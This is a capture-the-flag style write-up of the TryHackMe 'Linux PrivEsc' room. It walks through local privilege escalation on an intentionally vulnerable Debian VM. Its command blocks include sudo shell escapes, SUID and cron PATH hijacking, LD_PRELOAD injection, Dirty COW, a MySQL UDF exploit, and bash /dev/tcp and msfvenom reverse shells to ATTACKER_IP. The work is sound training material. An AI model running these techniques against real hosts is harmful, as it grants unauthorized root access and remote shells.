# TryHackMe - Linux PrivEsc

* **Platform:** TryHackMe
* **Room:** Linux PrivEsc
* **Difficulty:** Medium
* **Tools Used:** SSH, Nmap, LinPEAS, Linux Exploit Suggester, John the Ripper, msfvenom, Netcat

## TL;DR Summary

```text
Local Privilege Escalation Practice
        ├─ System Enumeration
        ├─ File Permissions and Sudo
        ├─ SUID, Cron and Capabilities
        ├─ Passwords and Keys
        ├─ NFS and Kernel Security
        └─ Automated Enumeration
```

These are independent exercises on an intentionally vulnerable Debian VM, not a single attack chain. The intended baseline for each exercise is the room-provided low-privileged account.

## Enumeration

I started by identifying the SSH service on the Debian target.

```bash
export ip=10.10.10.10
nmap -Pn -sV -p 22 $ip

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH
```

I connected using the low-privileged `user` account supplied by the room.

```bash
ssh -oHostKeyAlgorithms=+ssh-rsa user@$ip

user@debian:~$ whoami
user

user@debian:~$ id
uid=1000(user) gid=1000(user) groups=1000(user)
```

I collected basic host information.

```bash
uname -a
Linux debian 4.4.0-116-generic x86_64 GNU/Linux

cat /etc/os-release
PRETTY_NAME="Debian GNU/Linux"
```

I checked the current user, groups, interfaces, processes, and scheduled jobs.

```bash
whoami
id
groups
ip addr
ps aux
cat /etc/crontab

user
uid=1000(user) gid=1000(user) groups=1000(user)
user adm cdrom sudo
```

## Analysis

### Readable Shadow File

The `/etc/shadow` file was readable by the current user.

```bash
ls -l /etc/shadow
-rw-r--r-- 1 root shadow 1,240 /etc/shadow

cat /etc/shadow | grep '^root:'
root:********************************:...
```

I copied the root hash to Kali and attempted to recover the password with John. The hash value is masked in this write-up.

```bash
echo 'root:********************************' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

Loaded 1 password hash
******************************** (root)
```

### Writable Shadow File

The room also contained a writable shadow configuration.

```bash
ls -l /etc/shadow
-rw-rw-rw- 1 root shadow 1,240 /etc/shadow
```

I generated a new SHA-512 password hash and replaced the root hash.

```bash
mkpasswd -m sha-512 '********************************'

$6$********************************

su root
Password: ********************************
root@debian:~# whoami
root
```

### Writable Passwd File

I checked whether `/etc/passwd` was writable.

```bash
ls -l /etc/passwd
-rw-r--rw- 1 root root 1,800 /etc/passwd
```

I generated a password hash and added a new UID 0 account.

```bash
openssl passwd -1 '********************************'
$1$********************************

echo 'newroot:$1$********************************:0:0:root:/root:/bin/bash' >> /etc/passwd

su newroot
Password: ********************************
newroot@debian:~# id
uid=0(newroot) gid=0(root) groups=0(root)
```

### Sudo Rules

I listed the commands allowed through sudo.

```bash
sudo -l

User user may run the following commands:
    (root) /usr/bin/find
    (root) /usr/bin/vim
    (root) /usr/bin/nmap
    (root) /usr/bin/python
```

These programs can execute a shell when allowed with sudo. I validated one of the entries.

```bash
sudo find . -exec /bin/sh \; -quit

# whoami
root
```

### SUID Files

I searched for SUID binaries.

```bash
find / -perm -u=s -type f 2>/dev/null

/usr/bin/passwd
/usr/bin/sudo
/usr/bin/find
/usr/bin/nmap
/usr/local/bin/suid-env
/usr/local/bin/suid-env2
```

The SUID listing is only an enumeration result. Do not copy `/bin/bash` as an unprivileged user and assume it becomes root; the copied file remains owned by that user. Use the specific SUID, sudo, or PATH-hijacking technique demonstrated in the following sections.

### PATH Hijacking

I inspected a SUID program that called another command without using an absolute path.

```bash
strings /usr/local/bin/suid-env | grep service
service apache2 start
```

I created a malicious replacement in a writable directory and placed it first in `PATH`.

```bash
cat > /tmp/service <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF

chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/suid-env
/tmp/rootbash -p

rootbash-4.4# whoami
root
```

### Cron Jobs

I inspected the system-wide cron file.

```bash
cat /etc/crontab

* * * * * root /usr/local/bin/overwrite.sh
* * * * * root /usr/local/bin/compress.sh
```

The overwrite script was world-writable.

```bash
ls -l /usr/local/bin/overwrite.sh
-rwxrwxrwx 1 root root 88 /usr/local/bin/overwrite.sh
```

### Capabilities

I searched for binaries with Linux capabilities.

```bash
getcap -r / 2>/dev/null

/usr/bin/python2.7 = cap_setuid+ep
/usr/bin/tar = cap_dac_read_search+ep
```

A Python binary with `cap_setuid` could set its UID to zero.

## Exploitation

### Sudo Shell Escape

I used the sudo permission for `find` to start a root shell.

```bash
sudo find / -exec /bin/bash \; -quit

root@debian:~# whoami
root
```

For a binary without a direct shell escape, I used the allowed command to read or overwrite a protected file.

```bash
sudo nmap --interactive

nmap> !sh
# whoami
root
```

### Sudo Shared-Object Injection

I compiled the supplied preload source into a shared object.

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /home/user/tools/sudo/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/bin/apache2

# whoami
root
```

I also tested library-path hijacking against a sudo-allowed program.

```bash
ldd /usr/sbin/apache2
        libcrypt.so.1 => /lib/x86_64-linux-gnu/libcrypt.so.1

gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp apache2

# whoami
root
```

### Cron File Permissions

I replaced the writable cron script with a reverse shell.

```bash
cat > /usr/local/bin/overwrite.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/10.10.10.20/4444 0>&1
EOF

chmod +x /usr/local/bin/overwrite.sh
nc -nvlp 4444

listening on [any] 4444 ...
Connection received
root@debian:~# whoami
root
```

### Cron PATH Hijacking

The cron environment placed `/home/user` before system directories.

```bash
grep PATH /etc/crontab
PATH=/home/user:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

I created a malicious `overwrite.sh` in the user directory.

```bash
cat > /home/user/overwrite.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +xs /tmp/rootbash
EOF

chmod +x /home/user/overwrite.sh
sleep 60
/tmp/rootbash -p

rootbash-4.4# whoami
root
```

### Cron Wildcard Abuse

The compression script used a wildcard with `tar`.

```bash
cat /usr/local/bin/compress.sh

tar czf /tmp/backup.tar.gz *
```

I created tar checkpoint filenames that executed my payload.

```bash
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=shell.elf
chmod +x /home/user/shell.elf
```

When the cron job ran, `tar` executed the reverse shell as root.

### Linux Capabilities

I used the Python capability to set the effective UID to zero.

```bash
python -c 'import os; os.setuid(0); os.system("/bin/bash")'

root@debian:~# whoami
root
```

The `tar` capability could also be abused to read files that the user normally could not access.

## Privilege Escalation

### History and Configuration Files

I inspected shell history files for passwords entered on the command line.

```bash
cat ~/.*history | grep -iE 'pass|mysql|su'

mysql -u root -p********************************
su root
```

I checked configuration files in the home directory.

```bash
ls -la /home/user
myvpn.ovpn
tools

cat /home/user/myvpn.ovpn
auth-user-pass /home/user/.vpn/auth.txt

cat /home/user/.vpn/auth.txt
********************************
```

The recovered credential could be used with `su` when it matched the root password.

### Root SSH Key

I searched the root directory for readable private keys.

```bash
ls -la /
drwxr-xr-x 2 root root 4,096 .ssh

ls -l /.ssh
-rw-r--r-- 1 root root 1,700 root_key
```

I copied the key to Kali, fixed its permissions, and used it for SSH authentication.

```bash
chmod 600 root_key
ssh -i root_key -oPubkeyAcceptedKeyTypes=+ssh-rsa -oHostKeyAlgorithms=+ssh-rsa root@$ip

root@debian:~# whoami
root
```

### NFS Root Squashing

I inspected the NFS exports.

```bash
cat /etc/exports

/tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)
```

The `no_root_squash` option allowed files created by root on Kali to retain UID 0 on the target.

```bash
sudo mkdir -p /tmp/nfs
sudo mount -o rw,vers=3 $ip:/tmp /tmp/nfs

msfvenom -p linux/x86/exec CMD="/bin/bash -p" -f elf -o /tmp/nfs/shell.elf
chmod +xs /tmp/nfs/shell.elf

/tmp/shell.elf
root@debian:~# whoami
root
```

### Kernel Exploit

I used Linux Exploit Suggester to identify possible kernel exploits.

```bash
perl /home/user/tools/kernel-exploits/linux-exploit-suggester-2/linux-exploit-suggester-2.pl

[+] Dirty COW
[+] Potential kernel exploit found
```

I compiled the supplied Dirty COW source and executed it.

```bash
gcc -pthread /home/user/tools/kernel-exploits/dirtycow/c0w.c -o c0w
./c0w

/usr/bin/passwd overwritten
/tmp/bak created

/usr/bin/passwd
passwd-4.4# whoami
root
```

Kernel exploits can destabilize the host, so they should only be used after safer configuration and credential checks.

### Automated Enumeration

I ran the supplied enumeration scripts to compare their findings.

```bash
/home/user/tools/privesc-scripts/linpeas.sh
/home/user/tools/privesc-scripts/LinEnum.sh
/home/user/tools/privesc-scripts/linuxprivchecker.py

Potential findings:
- Writable /etc/shadow
- SUID binaries
- Sudo permissions
- Writable cron scripts
- Exposed credentials
- NFS no_root_squash
```

## Official Task-by-Task Runbook

The following sections document the official exercises that were previously only summarized. Start each exercise again as the low-privileged `user` account and verify the result with `id` before moving to the next task.

### Task 2 — MySQL UDF Service Exploit

```bash
cd /home/user/tools/mysql-udf
gcc -g -c raptor_udf2.c -fPIC
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
mysql -u root
```

Run these statements inside MySQL:

```bash
use mysql;
create table foo(line blob);
insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
select do_system('cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash');
exit
/tmp/rootbash -p
id
uid=0(root) gid=0(root) groups=0(root)
rm /tmp/rootbash
exit
```

### Task 6 — Sudo Shell Escape Coverage

```bash
sudo -l
sudo find . -exec /bin/bash \; -quit
sudo vim -c ':!/bin/bash'
sudo nmap --interactive
nmap> !sh
sudo python -c 'import os; os.system("/bin/bash")'
```

Run `id` after each permitted program and exit the root shell before testing the next one. If a listed program has no direct shell escape, document its name and test its file-read/write capability instead.

### Task 7 — Sudo Environment Variables

```bash
sudo -l
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /home/user/tools/sudo/preload.c
sudo LD_PRELOAD=/tmp/preload.so /usr/bin/find . -maxdepth 0
id
```

For the library-path exercise, first confirm that the selected binary is allowed by `sudo -l`:

```bash
ldd /usr/sbin/apache2
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp /usr/sbin/apache2
id
```

### Task 8 — Cron File Permissions

```bash
cat /etc/crontab
ls -l /usr/local/bin/overwrite.sh
cat > /usr/local/bin/overwrite.sh <<'EOF'
#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1
EOF
chmod +x /usr/local/bin/overwrite.sh
nc -nvlp 4444
```

Wait for the one-minute cron interval, verify the received shell with `id`, then restore or remove the test payload.

### Task 9 — Cron PATH Hijacking

```bash
grep '^PATH=' /etc/crontab
cat > /home/user/overwrite.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +xs /tmp/rootbash
EOF
chmod +x /home/user/overwrite.sh
sleep 60
/tmp/rootbash -p
id
rm /tmp/rootbash
```

### Task 10 — Cron Wildcard Abuse

```bash
msfvenom -p linux/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f elf -o /home/user/shell.elf
chmod +x /home/user/shell.elf
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=shell.elf
nc -nvlp 4444
```

Clean up after confirming the root shell:

```bash
rm /home/user/shell.elf
rm /home/user/--checkpoint=1
rm /home/user/--checkpoint-action=exec=shell.elf
```

### Task 11 — SUID Known Exploit

```bash
find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2>/dev/null
/home/user/tools/suid/exim/cve-2016-1531.sh
id
```

The exploit is specific to the Exim version supplied by the room.

### Task 12 — SUID Shared-Object Injection

```bash
/usr/local/bin/suid-so
strace /usr/local/bin/suid-so 2>&1 | grep -iE 'open|access|no such file'
mkdir -p /home/user/.config
gcc -shared -fPIC -o /home/user/.config/libcalc.so /home/user/tools/suid/libcalc.c
/usr/local/bin/suid-so
id
```

### Task 13 — SUID PATH Environment Variable

```bash
strings /usr/local/bin/suid-env | grep 'service apache2 start'
gcc -o service /home/user/tools/suid/service.c
PATH=.:$PATH /usr/local/bin/suid-env
id
```

### Task 14 — SUID Shell Function Import

```bash
/bin/bash --version
function /usr/sbin/service { /bin/bash -p; }
export -f /usr/sbin/service
/usr/local/bin/suid-env2
id
```

This exercise depends on the vulnerable Bash version supplied by the room.

### Task 15 — SUID PS4 Debugging Abuse

```bash
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash)' /usr/local/bin/suid-env2
/tmp/rootbash -p
id
rm /tmp/rootbash
```

### Task 21 — Privilege-Escalation Scripts

```bash
/home/user/tools/privesc-scripts/linpeas.sh
/home/user/tools/privesc-scripts/LinEnum.sh
python3 /home/user/tools/privesc-scripts/linuxprivchecker.py
```

Compare the three outputs with the manually confirmed findings: writable shadow/passwd files, sudo rules, SUID binaries, writable cron files, exposed credentials, NFS `no_root_squash`, and kernel candidates.

These exercises are independent. Each result must be attributed to the low-privileged starting context and the privileges actually demonstrated.

### Additional Security Concepts

* **Service security:** Services run under configured accounts. Excessive service privileges or weaker-than-intended access controls can violate the system's privilege boundary.
* **SUID and SGID:** These permission bits affect a process's effective user or group identity in the relevant execution context. Their presence alone is not evidence of a vulnerability.
* **Privilege verification:** A successful operation and an elevated identity are distinct observations. Record only the level of access demonstrated by the lab result.

### Official Coverage

| Official task | Procedure status |
| --- | --- |
| Tasks 1–6 | Documented in the preceding sections and runbook |
| Tasks 7–10 | Documented in the official task runbook |
| Tasks 11–15 | Documented in the official task runbook |
| Tasks 16–20 | Documented in the preceding sections |
| Task 21 | All three supplied scripts documented in the official task runbook |

For every task, the completion evidence is the command result from the deployed room VM. Record `id` or the requested task answer after following the procedure; do not infer one task's result from another task.

## What We Learned

* Always begin privilege escalation with complete local enumeration.
* Insecure read access to `/etc/shadow` or unauthorized write access to account files can expose or compromise credentials. Read access to `/etc/passwd` is normally expected on Linux.
* Sudo permissions must be checked against shell escapes and file-read capabilities.
* SUID binaries, PATH resolution, and Linux capabilities can turn a low-privileged command into root execution.
* Insecure scheduled-task configuration and writable scripts can introduce serious privilege-boundary weaknesses.
* History files, configuration files, and private SSH keys often contain reusable credentials.
* NFS exports with `no_root_squash` allow root-owned files to be created remotely.
* Kernel exploits are a last resort because they can crash or corrupt the target.
* Automated tools are useful for finding candidates, but every finding should be manually validated.
